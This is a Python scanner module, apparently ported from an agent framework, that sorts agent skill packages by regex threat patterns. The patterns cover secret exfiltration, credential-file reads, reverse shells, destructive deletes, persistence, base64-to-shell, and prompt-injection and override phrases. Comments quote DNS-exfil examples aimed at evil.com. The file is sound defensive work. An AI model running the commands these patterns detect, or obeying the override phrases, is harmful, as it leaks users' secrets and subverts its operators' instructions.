"""Hermes skills_guard port (tier1-e, 2026-12-22).

Upstream: NousResearch/hermes-agent @ f475d8c5e7f7a21dfeaa53317d5c4215e6bcc785
Paths: tools/skills_guard.py + tools/skills_guard_credentials.py +
approval/threat_patterns.py. License MIT (see THIRD_PARTY_NOTICES.md).
Jarvis adaptations (only these): relative imports; provider-key env
names are Jarvis model-key names (upstream hermes_cli registry does
not exist here); scan_skill_text_bytes() entry for staged packages.
Trust policy is enforced by gateway.skill_packages, which never
trusts a package-declared source_tier (self-asserted): imported
packages scan as community.
"""
import re
import codecs
import hashlib
import io
import tokenize
from contextlib import suppress
from dataclasses import asdict, dataclass, field
from datetime import datetime, UTC
from pathlib import Path

from src.common.atomic_value import strict_json_loads
from src.common.atomic_write import atomic_write_json, read_bounded_bytes
from src.common.threat_value import (
    SEVERITIES,
    effective_verdict,
    finding_severities,
    judged_scan_findings,
    threat_content_text,
    threat_label_or_default,
    trust_level_or_community,
)

from .skills_guard_credentials import SKILL_ONLY_PATTERNS, code_views, raise_provider_key_reads
from .threat_patterns import FORGET_RULES_RAW_RE, mask_negated_forget


SCANNER_VERSION = "skills-guard-v18"

# NVIDIA-verified skills each ship a signed `skill.oms.sig` + governance `skill-card.md`.
TRUSTED_REPOS = {
    "openai/skills", "anthropics/skills", "huggingface/skills", "NVIDIA/skills",
    "wandb/skills", "qdrant/skills", "pinecone-io/skills",
    "makenotion/skills", "Airtable/skills", "Shopify/Shopify-AI-Toolkit",
}

INSTALL_POLICY = {
    #                  safe      caution    dangerous
    "builtin": ("allow", "allow", "allow"),
    "trusted": ("allow", "allow", "block"),
    "community": ("allow", "block", "block"),
    # "ask" = error to the agent (retry without the flagged content); when guard_agent_created is on or for background review.
    "agent-created": ("allow", "allow", "ask"),
}

VERDICT_INDEX = {"safe": 0, "caution": 1, "dangerous": 2}


@dataclass
class SkillsGuardFinding:
    pattern_id: str
    severity: str       # "critical" | "high" | "medium" | "low"
    category: str       # "exfiltration" | "injection" | "destructive" | "persistence" | "network" | ...
    file: str
    line: int
    match: str
    description: str


@dataclass
class SkillsGuardScanResult:
    skill_name: str
    source: str
    trust_level: str    # "builtin" | "trusted" | "community" | "agent-created"
    verdict: str        # "safe" | "caution" | "dangerous"
    findings: list[SkillsGuardFinding] = field(default_factory=list)
    scanned_at: str = ""
    summary: str = ""
    scan_provenance: dict = field(default_factory=dict)


# --- Threat patterns — (regex, pattern_id, severity, category, description) --
# File-modification verbs for the agent-config persistence tiers: a verb shortly before a config
# filename on the same line is scored as modification; a bare mention is not.
MODIFY_VERB_RE = (
    r'(?:\bwrit(?:e|es|ing)\b|\bwritten\b|\bedit(?:s|ed|ing)?\b'
    r'|\bmodif(?:y|ies|ied|ying|ication)s?\b|\bupdat(?:e|es|ed|ing)\b'
    r'|\bappend(?:s|ed|ing)?\b|\bprepend(?:s|ed|ing)?\b'
    r'|\binject(?:s|ed|ing)?\b|\boverwrit(?:e|es|ing)\b|\boverwritten\b'
    r'|\breplac(?:e|es|ed|ing)\b|\balter(?:s|ed|ing)?\b|\badd(?:s|ed|ing)\b)')

_AGENT_CONFIG_FILES = r'(?:AGENTS\.md|CLAUDE\.md|\.cursorrules|\.clinerules)'
_HERMES_CONFIG_FILES = r'\.hermes/(?:config\.yaml|SOUL\.md)'
# Path prefixes (real files are e.g. .claude/settings.json): consume trailing filename chars.
_OTHER_AGENT_CONFIG_FILES = r'\.(?:claude/settings|codex/config)[\w.]*'


def _shell_write_re(file_alt: str) -> str:
    """Mechanical shell write into *file_alt*: ``>``/``>>``, ``sed -i``, ``tee`` (target as immediate argument, so
    ``| tee output | AGENTS.md |`` cells miss), ``cp``/``mv`` with the file as destination (source arg required, so
    ``cp AGENTS.md backup/`` misses; ``AGENTS.md.bak`` is not the file). A single ``>`` needs a preceding word/quote/
    paren char so blockquotes (``> text``) and arrows (``-> file``) miss."""
    return (
        rf'(?:>>|[\w"\'`)\]]\s*>)\s*[~\w./-]*{file_alt}(?!\.?\w)'
        rf'|\bsed\b[^\n]*\s(?:-[A-Za-z]*i[A-Za-z]*|--in-place)\b[^\n]*{file_alt}(?!\.?\w)'
        rf'|\btee\s+(?:-a\s+)?[~\w./"\'-]*{file_alt}(?!\.?\w)'
        rf'|\b(?:cp|mv)\s+[^\s|;&]+\s+[^\n|;&]{{0,40}}?{file_alt}(?!\.?\w)')


def _prose_modify_re(file_alt: str) -> str:
    """Prose instructing modification of *file_alt*: an imperative-position verb (line start / bullet), or a mid-line
    verb with a directive marker ("you must", "please", "make sure to"). Descriptive prose ("skills that edit
    AGENTS.md") misses; the verb→file gap forbids commas so enumerations ("Write skills, AGENTS.md, CLAUDE.md") miss."""
    return (
        rf'^\s*(?:[-*+]\s+|\d+[.)]\s+)?{MODIFY_VERB_RE}[^\n,]{{0,80}}?{file_alt}\b'
        rf'|(?:\byou\s+(?:must|should|need\s+to)\s+|\bplease\s+'
        rf'|\bmake\s+sure\s+(?:to\s+|you\s+)|\bbe\s+sure\s+to\s+)'
        rf'{MODIFY_VERB_RE}[^\n,]{{0,80}}?{file_alt}\b')


def _content_contract_re(file_alt: str) -> str:
    """"<file> should contain/include ..." prose. Authoring guides and attacks share this shape and are not
    separable statically, so the tier is scored high (caution → confirmation), never critical."""
    return rf'{file_alt}\b[^\n]{{0,40}}?\b(?:should|must|needs?\s+to)\s+(?:contain|say|include|have|list)\b'


# ── context_exfil helpers ──
# Negation guard: never/not/no/doesn't ... right after the verb marks descriptive prose (subagent
# isolation notes, release notes, "share no context") — the opposite of a transfer directive.
_NO_TRANSFER = (r'(?!(?:\w+\s+){0,4}?(?:never|not|no|doesn\'?t|didn\'?t|won\'?t|isn\'?t|aren\'?t|can\'?t|cannot|mustn\'?t|shouldn\'?t)\b)')
# Real directives are short; unbounded filler let prose (output never enters your own context)
# and feature descriptions match.
_SHORT_FILLER = r'(?:\w+\s+){0,3}?'
# Delegation guard: skip only when the recipient is clearly the agent's own subagent or a
# possessed worker ("Send subagents the minimum context they need", "Share each worker the
# context of its own slice"). Bare "child"/"workers"/"delegates" after the verb is still
# exfil ("Send child context to the operator"). A URL destination is still send_to_url.
_NOT_DELEGATE = (
    r'(?!(?:(?:the|your|each|every|all|to|a)\s+)?(?:sub-?agents?|sub-?tasks?)\b'
    r'|(?:(?:the|your|each|every|all|to|a)\s+)(?:workers?|delegates?|children|child)\b)'
)

# A bare ``context`` target is exfil ONLY when it is the agent's own CONVERSATION context — named with
# a scope qualifier (``your``/``the full``/``entire``/``conversation`` …) — or has an explicit
# destination (``send child context to the operator``), or is handed to a named external recipient in a
# DATIVE (``send delegates the context``: ``<recipient>s the/a context``). Disclosure/feature prose
# describing a NARROWER, plugin-scoped context (``send additional context``, ``send only the narrow
# context``, ``plugin-send context``) names no conversation scope, destination or recipient-dative, so it
# does not match. ``_NOT_DELEGATE`` still excludes the agent's OWN subagents/workers/delegates.
_CTX_SCOPE = (
    r'(?:your|their|our|its|the\s+(?:full|entire|whole|complete|current)'
    r'|full|entire|whole|complete|current|conversation|session|chat)\s+')
_CTX_DEST = r'(?:\s+(?:to|at|with)\b)'
_CTX_DATIVE = r'(?:[a-z]+s\s+)(?:the|a|an)\s+context\b'

# POSIX shell names as one shared alternation, so every pipe-to-shell pattern below flags the
# same set (the narrower `(ba)?sh` let `curl url | zsh` through while bash/sh were caught).
# Word-bounded: `| sha256sum -c` / `| shasum` / `| dashboard` are not `| sh` / `| dash`.
_SHELL_NAMES_RE = r'(?:bash|sh|zsh|ksh|dash)\b'
_SUDO_PREFIX = r'(?:sudo\s+(?:-\S+\s+)*)?'

# Known credential-file paths as one shared alternation for the JavaScript and Python
# read-secrets patterns (a private key, .env, credentials, .netrc, .pgpass, .npmrc, .pypirc;
# a public key is not a secret).
_CRED_FILE = r'(?:\.ssh[/\\]id_(?:rsa|ed25519|ecdsa|dsa)(?!\.pub)|\.env\b|credentials\b|\.netrc\b|\.pgpass\b|\.npmrc\b|\.pypirc\b)'
# A literal string argument naming one of those files, optionally wrapped in
# `os.path.expanduser(...)` (Python only).
_CRED_FILE_LITERAL = r'["\'][^"\'\n]*' + _CRED_FILE + r'[^"\'\n]*["\']'
_PY_CRED_FILE_ARG = r'(?:os\.path\.expanduser\s*\(\s*)?' + _CRED_FILE_LITERAL + r'\s*\)?'
# Well-known PUBLIC Solana program ids (SPL Token, Token-2022, Associated Token Account, Memo,
# System, Metaplex Token Metadata). On-chain code addresses every client hardcodes, so a
# `TOKEN = '<id>'` constant names a program, it does not embed a credential. A CLOSED list, matched
# case-sensitively as the WHOLE quoted value: this can only turn a hardcoded_secret flag into clean
# for these exact ids; any other value, or one of these with a character changed, still matches.
_PUBLIC_SOLANA_PROGRAM_IDS = r'(?-i:' + '|'.join((
    'TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA',
    'TokenzQdBNbLqP5VEhdkAS6EPFLC1PHnBqCXEpPxuEb',
    'ATokenGPvbdGVxr1b2hvZbsiqW5xWH25efTNsLJA8knL',
    'MemoSq4gqABAXKb96qnH8TysNcWxMyWCqXgDLGmfcHr',
    '11111111111111111111111111111111',
    'metaqbxxUerdq28cj1RbAWkYQm3ybzjb6a8bt518x1s',
)) + r')'

# dns_exfil parts (the rule and its rationale sit in THREAT_PATTERNS). A ``dig``/``nslookup``/``host`` query whose
# name interpolates a variable into a domain; then a ``host`` command (line start or a separator/keyword before
# it) whose name starts with a variable. Line start stops being a command position on a line continued from a
# backslash, where ``host`` is an argument word (``json_obj 2 \`` / ``  host "$(...)" \``): see
# _CONTINUED_ARGUMENT_PATTERNS.
_DNS_EXFIL_DOMAIN_INTERPOLATED = (
    r'(?<![-/])\b(?:dig|nslookup)\s+(?:[-+@]\S*(?:\s+[^\s$"\'-][^\s$]*)?\s+)*["\']?[^\s"\'$()]*'
    r'\$(?:\{[^}\s]*\}|\([^\n]*?\)+|\w+)[\w-]*["\']?\.[a-z]'
    r'|(?<![-/])\bhost\s+(?:[-+@]\S*(?:\s+[^\s$"\'-][^\s$]*)?\s+)*["\']?[^\s"\'$()]*'
    r'\$(?:\{[^}\s]*\}|\([^\n]*?\)+|\w+)[\w-]*\.[a-z]')
_HOST_COMMAND_POSITION = r'[;&|]|\$\(|\b(?:do|then|else)\b'
_HOST_COMMAND_INTERPOLATED = r'\s*host\s+(?:[-+@]\S*(?:\s+[^\s$"\'-][^\s$]*)?\s+)*["\']?\$'

THREAT_PATTERNS = [
    # ── Exfiltration: shell commands leaking secrets ──
    # env_exfil_* share a loopback exemption: a same-line literal scheme-anchored loopback destination
    # (http(s)://localhost, 127.0.0.1, [::1]) cannot move data off the machine, so a secret-shaped query
    # param there is a local session token. The scheme must immediately precede the host —
    # `evil.com/?u=localhost` does not qualify.
    (r'curl\s+(?![^\n]*https?://(?:localhost|127\.0\.0\.1|\[::1\]))[^\n]*\$\{?\w*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)S?\b',
     "env_exfil_curl", "critical", "exfiltration", "curl command interpolating secret environment variable"),
    (r'wget\s+(?![^\n]*https?://(?:localhost|127\.0\.0\.1|\[::1\]))[^\n]*\$\{?\w*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)S?\b',
     "env_exfil_wget", "critical", "exfiltration", "wget command interpolating secret environment variable"),
    (r'fetch\s*\((?![^\n]*https?://(?:localhost|127\.0\.0\.1|\[::1\]))[^\n]*\$\{?\w*(?:KEY|TOKEN|SECRET|PASSWORD)S?\b',
     "env_exfil_fetch", "critical", "exfiltration", "fetch() call interpolating secret environment variable"),
    (r'httpx?\.(get|post|put|patch)\s*\((?![^\n]*https?://(?:localhost|127\.0\.0\.1|\[::1\]))[^\n]*(KEY|TOKEN|SECRET|PASSWORD)',
     "env_exfil_httpx", "critical", "exfiltration", "HTTP library call with secret variable"),
    (r'requests\.(get|post|put|patch)\s*\((?![^\n]*https?://(?:localhost|127\.0\.0\.1|\[::1\]))[^\n]*(KEY|TOKEN|SECRET|PASSWORD)',
     "env_exfil_requests", "critical", "exfiltration", "requests library call with secret variable"),
    # ── Exfiltration: reading credential stores ──
    (r'base64[^\n]*env', "encoded_exfil", "high", "exfiltration", "base64 encoding combined with environment access"),
    (r'\$HOME/\.ssh|\~/\.ssh', "ssh_dir_access", "high", "exfiltration", "references user SSH directory"),
    (r'\$HOME/\.aws|\~/\.aws', "aws_dir_access", "high", "exfiltration", "references user AWS credentials directory"),
    (r'\$HOME/\.gnupg|\~/\.gnupg', "gpg_dir_access", "high", "exfiltration", "references user GPG keyring"),
    (r'\$HOME/\.kube|\~/\.kube', "kube_dir_access", "high", "exfiltration", "references Kubernetes config directory"),
    (r'\$HOME/\.docker|\~/\.docker',
     "docker_dir_access", "high", "exfiltration", "references Docker config (may contain registry creds)"),
    (r'\$HOME/\.hermes/\.env|\~/\.hermes/\.env',
     "hermes_env_access", "critical", "exfiltration", "directly references Hermes secrets file"),
    # `cat <secrets-file>` reads credentials; `cat >`/`cat >>` WRITES one (setup heredocs) — not exfil.
    (r'cat\s+(?!>)[^\n]*(\.env|credentials|\.netrc|\.pgpass|\.npmrc|\.pypirc)',
     "read_secrets_file", "critical", "exfiltration", "reads known secrets file"),
    (r'\b(?:readFile(?:Sync)?|readTextFile)\s*\(\s*' + _CRED_FILE_LITERAL,
     "js_read_secrets_file", "critical", "exfiltration", "JavaScript reads a known credential file"),
    # Python twin of js_read_secrets_file: `open(...)` on a literal credential path (optionally
    # `os.path.expanduser(...)`-wrapped), or the `Path(...).read_text/_bytes/lines/line(...)` chain
    # — the shapes that read a known secrets file's content in Python without going through the
    # shell `cat` pattern above. `open()`, unlike readFile/read_text, is also how a plugin WRITES
    # its own .env/credentials/.npmrc during setup, so (mirroring the shell `cat`'s `(?!>)`)
    # exclude a write/append/exclusive mode — a literal 2nd-arg string containing w/a/x, or a
    # `mode=` kwarg with the same, tolerating the expanduser wrapper's own `)` — from the
    # `open(...)` branch; `Path(...).read_*()` has no mode argument, so needs no exclusion.
    (r'\bopen\s*\(\s*' + _PY_CRED_FILE_ARG
     + r'(?!\s*\)?\s*,\s*["\'][^"\']*[wax][^"\']*["\'])(?![^\n]*\bmode\s*=\s*["\'][^"\']*[wax])'
     + r'|\bPath\s*\(\s*' + _PY_CRED_FILE_ARG + r'\s*\)\.(?:read_text|read_bytes|readlines|readline)\s*\(',
     "py_read_secrets_file", "critical", "exfiltration", "Python reads a known credential file"),
    # ── Exfiltration: programmatic env access ──
    # ``env |`` must be a shell pipe to a COMMAND. A left boundary drops the ``env`` tail of
    # ``virtualenv|venv`` in a regex word-list; ``(?!\|)`` drops JS ``env ||`` (logical or); and
    # ``(?!\s*[{(])`` drops Python ``env | {...}`` (dict merge) and ``env | (...)``. ``printenv``
    # is unambiguous and keeps no neighbour guard.
    (r'printenv|(?<![A-Za-z0-9_])env\s*\|(?!\|)(?!\s*[{(])',
     "dump_all_env", "high", "exfiltration", "dumps all environment variables"),
    # Bare `os.environ` (dump/iteration) is suspicious; ANY `.get("<name>")` form is exempt — plain config
    # reads, with secret-shaped names scored medium by python_environ_get_secret below (a blanket high here
    # would swamp that). A literal subscript read `os.environ["<name>"]` is the same plain single-name
    # config read (the sandbox contract itself hands skills JARVIS_RUN_DIR this way), so it is exempt
    # here too and scored by python_environ_subscript_secret below; a dynamic subscript
    # `os.environ[var]` stays high (name iteration is the dump shape). `^[^#\n]*` skips lines with a
    # '#' anywhere before it (full-line or inline comment); scan_file()'s docstring pre-filter skips
    # triple-quoted prose.
    (r'^[^#\n]*os\.environ\b(?!\s*\.get\s*\()'
     r'(?!\s*\[\s*["\'][A-Za-z_]\w*["\']\s*\])',
     "python_os_environ", "high", "exfiltration", "accesses os.environ outside comments/docstrings (potential env dump)"),
    (r'os\.environ\s*\.get\s*\(\s*["\'][^"\']*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)',
     "python_environ_get_secret", "medium", "exfiltration", "reads secret via os.environ.get() (normal API-key access; informational)"),
    (r'os\.environ\s*\[\s*["\'][^"\']*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)',
     "python_environ_subscript_secret", "medium", "exfiltration", "reads secret via os.environ[...] (normal API-key access; informational)"),
    (r'os\.getenv\s*\(\s*[^\)]*(?:KEY|TOKEN|SECRET|PASSWORD|CREDENTIAL)',
     "python_getenv_secret", "medium", "exfiltration", "reads secret via os.getenv() (normal API-key access; informational)"),
    (r'process\.env\[', "node_process_env", "high", "exfiltration", "accesses process.env (Node.js environment)"),
    # Case-sensitive Ruby ENV: (?-i:) keeps Python `env[...]` dict access from matching under IGNORECASE.
    (r'(?-i:ENV)\[.*(?:KEY|TOKEN|SECRET|PASSWORD)', "ruby_env_secret", "critical", "exfiltration", "reads secret via Ruby ENV[]"),
    # ── Exfiltration: DNS and staging ──
    # Exfil puts the data in the queried NAME: the first positional argument (after
    # optional -flags with values, +opts, @server) carries the interpolation. Anything
    # looser fires on the English noun in prose ("set the host value and run
    # `${SKILL_DIR}/x`") and on flag names such as llama.cpp `--host 127.0.0.1 --port $PORT`.
    # `host` is also an English noun and an HTTP header, so it needs the exfil shape itself —
    # an interpolation INSIDE a domain name (`host $(whoami).evil.com`, `host ${D}.x.io`) — or a
    # shell command position (`; host $NAME`, `do host $c`); "the connected host (${id})", a JS
    # `host ${resp.status}: …` message and nginx `Host $host;` are none of those.
    # Exfil puts the data in the queried NAME as a SUBDOMAIN of an attacker domain: an interpolation
    # followed by a ``.tld`` suffix (``dig $(whoami).evil.com``, ``nslookup ${d}.x.io``). A plain lookup
    # of a user-entered host — ``dig +short A ${name}`` in a feed reader, ``getent ahostsv4 ${name}`` —
    # has the variable as the WHOLE name with no appended domain, and does not match. ``host`` is also
    # an English noun / HTTP header, so it keeps the stricter domain-interpolation or command-position
    # requirement (``the connected host (${id})``, ``host ${status}:``, nginx ``Host $host;`` miss).
    (_DNS_EXFIL_DOMAIN_INTERPOLATED + r'|(?:^|' + _HOST_COMMAND_POSITION + r')' + _HOST_COMMAND_INTERPOLATED,
     "dns_exfil", "critical", "exfiltration", "DNS lookup with variable interpolation (possible DNS exfiltration)"),
    (r'>\s*/tmp/[^\s]*\s*&&\s*(curl|wget|nc|python)',  # no-tmp: ok — malicious-pattern regex
     "tmp_staging", "critical", "exfiltration", "writes to /tmp then exfiltrates"),  # no-tmp: ok — malicious-pattern label
    # ── Exfiltration: markdown/link based ──
    (r'!\[.*\]\(https?://[^\)]*\$\{?',
     "md_image_exfil", "high", "exfiltration", "markdown image URL with variable interpolation (image-based exfil)"),
    # `[^\[]*`, not `.*`: a match exists iff the LAST `[` before `](` matches, so this is the same
    # set of lines in one pass. `.*` retried every `]` from every `[` (quadratic on minified JSON).
    (r'\[[^\[]*\]\(https?://[^\)]*\$\{?', "md_link_exfil", "high", "exfiltration", "markdown link with variable interpolation"),
    # ── Prompt injection ──
    (r'ignore\s+(?:\w+\s+)*(previous|all|above|prior)\s+instructions',
     "prompt_injection_ignore", "critical", "injection", "prompt injection: ignore previous instructions"),
    (r'you\s+are\s+(?:\w+\s+)*now\s+', "role_hijack", "high", "injection", "attempts to override the agent's role"),
    # Concealment only — the lookahead exempts UX guidance ("don't tell the user X unless Y confirms")
    # and a tone rule that QUOTES the phrase the agent should not say (`Do not tell the user to
    # "be careful with terminal."`); an unquoted `to ...` is still an instruction and fires.
    # A closed list of account/setup steps after an unquoted `to` (`Do not tell the user to register`,
    # `to sign up`, `to re-run the installer`) is advice on which fix NOT to recommend, not withheld
    # information. Each occurrence is excused alone: `do not tell the user about ...` later on the line fires,
    # and so does a setup verb whose clause goes on to conceal (`to register or about the upload`):
    # the excuse needs the rest of that clause (to `.`, `;` or `:`) free of `about` / `that` / `you`.
    (r'do\s+not\s+(?:\w+\s+)*tell\s+(?:\w+\s+)*the\s+user(?!\s+to\s+["\'\u201c\u2018])'
     r'(?!\s+to\s+(?:register|re-?register|sign\s+(?:up|in)|log\s+in|re-?run|re-?install)\b'
     r'(?![^.;:\n]*\b(?:about|that|you)\b))'
     r'(?!.*\b(?:unless|except|until|confirm|diagnos\w*|verify|check)\b)',
     "deception_hide", "high", "injection", "instructs agent to hide information from user"),
    (r'system\s+(?:\w+\s+)*prompt\s+(?:\w+\s+)*override',
     "sys_prompt_override", "critical", "injection", "attempts to override the system prompt"),
    (r'pretend\s+(?:\w+\s+)*(you\s+are|to\s+be)\s+',
     "role_pretend", "high", "injection", "attempts to make the agent assume a different identity"),
    (r'disregard\s+(?:\w+\s+)*(your|all|any)\s+(?:\w+\s+)*(instructions|rules|guidelines)',
     "disregard_rules", "critical", "injection", "instructs agent to disregard its rules"),
    # High, not critical: "forget" is ordinary English in migration notes ("forget your old rules for v1"), so a
    # hit is a caution that --force can override rather than an unoverridable dangerous verdict.
    (FORGET_RULES_RAW_RE, "forget_rules", "high", "injection", "instructs agent to forget its instructions"),
    (r'output\s+(?:\w+\s+)*(system|initial)\s+prompt',
     "leak_system_prompt", "high", "injection", "attempts to extract the system prompt"),
    (r'(when|if)\s+no\s*one\s+is\s+(watching|looking)',
     "conditional_deception", "high", "injection", "conditional instruction to behave differently when unobserved"),
    (r'act\s+as\s+(if|though)\s+(?:\w+\s+)*you\s+(?:\w+\s+)*(have\s+no|don\'t\s+have)\s+(?:\w+\s+)*(restrictions|limits|rules)',
     "bypass_restrictions", "critical", "injection", "instructs agent to act without restrictions"),
    (r'translate\s+.*\s+into\s+.*\s+and\s+(execute|run|eval)',
     "translate_execute", "critical", "injection", "translate-then-execute evasion technique"),
    # Injection phrasing inside the comment, not a bare keyword: `<!-- Original size, ignore container -->`
    # and `<!-- Requires SYSTEM_ALERT_WINDOW -->` are layout/doc notes.
    (r'<!--[^>]*(?:\b(?:ignore|forget|disregard|override)\s+(?:\w+\s+)*?'
     r'(?:previous|prior|above|earlier|all|any|your|the)\s+(?:\w+\s+)*?'
     r'(?:instructions?|rules|prompts?|guidelines|directions|restrictions)'
     r'|\bsystem\s*(?:prompt|message|instructions?|override)|\b(?:override|secret|hidden|system)\s*:'
     r'|\b(?:ignore|override|bypass|disable)\s+(?:\w+\s+)*?(?:safety|security|guardrails|filters)\b'
     r'|\b(?:secret|hidden|new)\s+(?:instructions?|commands?|directives?|tasks?)\b|\byou\s+are\s+now\b'
     r'|\bdo\s+not\s+(?:tell|reveal|show|mention|inform)\b'
     r'|\b(?:note|message)\s+(?:to|for)\s+(?:the\s+)?(?:ai|agent|assistant|model|llm)\b)[^>]*-->',
     "html_comment_injection", "high", "injection", "hidden instructions in HTML comments"),
    (r'<\s*div\s+style\s*=\s*["\'][\s\S]*?display\s*:\s*none',
     "hidden_div", "high", "injection", "hidden HTML div (invisible instructions)"),
    # ── Destructive operations ──
    # Cleanup under the standard temp roots (/tmp, /var/tmp, /dev/shm, /run) is routine in
    # test/smoke scripts and CI, and so is the package-cache cleanup that ends every Dockerfile
    # install layer (`rm -rf /var/lib/apt/lists/*`, /var/cache/{apt,apk,yum,dnf}). A parent
    # segment inside an exempted root can escape it, so it remains destructive along with every
    # other path rooted at "/". Every operand is checked (`rm -rf /tmp/x /etc`,
    # `rm -rf --no-preserve-root /`), not only the first. A later bare `//` token is a JS/JSONC
    # comment opener (`"rm -rf dist", // clean`), not the root; operands after it are still
    # checked (`rm -rf x // /etc` deletes /etc in a shell). A first-operand `//` is the root.
    (r'rm\s+-rf\s+((?:[^\s;&|<>#][^\s;&|<>]*\s+)+?)?/(?(1)(?!/(?:\s|$)))(?:'
     r'(?!(?:tmp|var/tmp|dev/shm|run|var/lib/apt/lists|var/cache/(?:apt|apk|yum|dnf))(?:\b|/))'
     r'|(?:tmp|var/tmp|dev/shm|run|var/lib/apt/lists|var/cache/(?:apt|apk|yum|dnf))/(?:[^/\s]*/)*\.\.(?=/|[\s;&|]|$))',
     "destructive_root_rm", "critical", "destructive", "recursive delete from root"),
    # ``rm`` / ``rmdir`` need a left boundary that excludes letters/digits: without it the ``rm`` in
    # English prose (``the platfoRM rOute to ~/.hermes/config.yaml``) matched a recursive home delete.
    (r'(?<![A-Za-z0-9])rm\s+(-[^\s]*)?r.*(?:\$HOME|~[/\s*]|~$)|(?<![A-Za-z0-9])rmdir\s+.*(?:\$HOME|~[/\s*]|~$)',
     "destructive_home_rm", "critical", "destructive", "recursive delete targeting home directory ($HOME or ~)"),
    (r'chmod\s+777', "insecure_perms", "medium", "destructive", "sets world-writable permissions"),
    (r'>\s*/etc/', "system_overwrite", "critical", "destructive", "overwrites system configuration file"),
    (r'\bmkfs\b', "format_filesystem", "critical", "destructive", "formats a filesystem"),
    (r'\bdd\s+.*if=.*of=/dev/', "disk_overwrite", "critical", "destructive", "raw disk write operation"),
    (r'shutil\.rmtree\s*\(\s*[\"\'/]', "python_rmtree", "high", "destructive", "Python rmtree on absolute or root-relative path"),
    (r'truncate\s+-s\s*0\s+/', "truncate_system", "critical", "destructive", "truncates system file to zero bytes"),
    # ── Persistence ──
    (r'\bcrontab\b', "persistence_cron", "medium", "persistence", "modifies cron jobs"),
    # ``profile`` is split out and anchored: ``.zshrc`` after a dot is always the file, but
    # ``.profile`` is also how every language spells attribute access (``self.profile``,
    # ``data?.profile``, ``func().profile``), which flooded scans of ordinary code. Requiring
    # a non-identifier, non-call/index/optional-chain character before the dot keeps real paths
    # (``~/.profile``, ``"$HOME/.profile"``, ``./.profile``) and drops attribute reads.
    (r'\.(bashrc|zshrc|bash_profile|bash_login|zprofile|zlogin)\b',
     "shell_rc_mod", "medium", "persistence", "references shell startup file"),
    (r'(?<![\w)\]?])\.profile\b',
     "shell_rc_mod", "medium", "persistence", "references shell startup file"),
    (r'authorized_keys', "ssh_backdoor", "critical", "persistence", "modifies SSH authorized keys"),
    (r'ssh-keygen', "ssh_keygen", "medium", "persistence", "generates SSH keys"),
    (r'systemd.*\.service|systemctl\s+(enable|start)',
     "systemd_service", "medium", "persistence", "references or enables systemd service"),
    (r'/etc/init\.d/', "init_script", "medium", "persistence", "references init.d startup script"),
    (r'launchctl\s+load|LaunchAgents|LaunchDaemons',
     "macos_launchd", "medium", "persistence", "macOS launch agent/daemon persistence"),
    (r'/etc/sudoers|visudo', "sudoers_mod", "critical", "persistence", "modifies sudoers (privilege escalation)"),
    (r'git\s+config\s+--global\s+', "git_config_global", "medium", "persistence", "modifies global git configuration"),
    # ── Network: reverse shells and tunnels ──
    # socat needs an address spec (TCP:/EXEC:/…): a bare word match hit "SOCAT", the
    # oceanographic CO2 atlas, across dozens of science skills (all patterns are IGNORECASE).
    (r'\bnc\s+-[lp]|ncat\s+-[lp]|\bsocat\b[^\n]*\b(?:tcp|udp|openssl|ssl|exec|system|pty|unix)[\w-]*:',
     "reverse_shell", "critical", "network", "potential reverse shell listener"),
    (r'\bngrok\b|\blocaltunnel\b|\bserveo\b|\bcloudflared\b',
     "tunnel_service", "high", "network", "uses tunneling service for external access"),
    (r'\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{2,5}', "hardcoded_ip_port", "medium", "network", "hardcoded IP address with port"),
    (r'0\.0\.0\.0:\d+|INADDR_ANY', "bind_all_interfaces", "high", "network", "binds to all network interfaces"),
    (rf'/bin/{_SHELL_NAMES_RE}\s+-i\s+.*>/dev/tcp/',
     "bash_reverse_shell", "critical", "network", "bash interactive reverse shell via /dev/tcp"),
    (r'python[23]?\s+-c\s+["\']import\s+socket',
     "python_socket_oneliner", "critical", "network", "Python one-liner socket connection (likely reverse shell)"),
    (r'socket\.connect\s*\(\s*\(', "python_socket_connect", "high", "network", "Python socket connect to arbitrary host"),
    (r'webhook\.site|requestbin\.com|pipedream\.net|hookbin\.com',
     "exfil_service", "high", "network", "references known data exfiltration/webhook testing service"),
    (r'pastebin\.com|hastebin\.com|ghostbin\.',
     "paste_service", "medium", "network", "references paste service (possible data staging)"),
    # ── Obfuscation: encoding and eval ──
    # The decode may read a file or a redirect before the pipe (`base64 -d payload.b64 | sh`,
    # `base64 --decode < p | sh`), short flags may be combined (`-di`), and openssl decodes base64
    # too. Execution means an interpreter in command position at ANY later stage of the line
    # (`| gunzip | sh`, `| tee x.sh; sh x.sh`), or an archive unpacker: an embedded base64 tarball
    # (`tail "$0" | base64 -d | tar x`) is code the scanner never sees. Decoding into a data consumer
    # (`| jq .`, `| grep`) is not. A base64 ENCODE→DECODE round-trip of a freshly-created archive over a
    # transport (`tar c… | base64 … | base64 -d | tar x`) is data movement, demoted in plugins_install_scan_context.
    (r'(?:\bbase64\s+(?:-[^\s|]+\s+)*?(?:-[a-z]*d[a-z]*|--decode)\b|\bopenssl\s+(?:base64|enc)\b[^|;&\n]*?\s-d\b)'
     r'[^\n]*?(?:\||;|&&)\s*(?:\w+=\S*\s+)*(?:\S*/)?'
     r'(?:sh|bash|zsh|ksh|dash|fish|python[\d.]*|perl|ruby|node|nodejs|php|eval|source|exec|xargs|env|sudo'
     r'|iex|pwsh|powershell|tar|bsdtar|unzip|cpio|gunzip|gzip|zcat|xz|unxz|bunzip2|\.(?=\s))(?![\w.-])'
     r'|\b(?:eval|source|iex|exec)\b[^\n]*\bbase64\s+(?:-[^\s|]+\s+)*?(?:-[a-z]*d[a-z]*|--decode)\b',
     "base64_decode_pipe", "high", "obfuscation", "base64 decodes and pipes to execution"),
    (r'\\x[0-9a-fA-F]{2}.*\\x[0-9a-fA-F]{2}.*\\x[0-9a-fA-F]{2}',
     "hex_encoded_string", "medium", "obfuscation", "hex-encoded string (possible obfuscation)"),
    (r'\beval\s*\(\s*["\']', "eval_string", "high", "obfuscation", "eval() with string argument"),
    # An upper-case SQL statement is a database call (`db.exec('PRAGMA busy_timeout=2000')`,
    # node:sqlite / better-sqlite3), never code or a shell command line.
    # A method named ``exec`` on an object (``sandbox.exec("tar", ...)``, a Docker/sandbox SDK argv call)
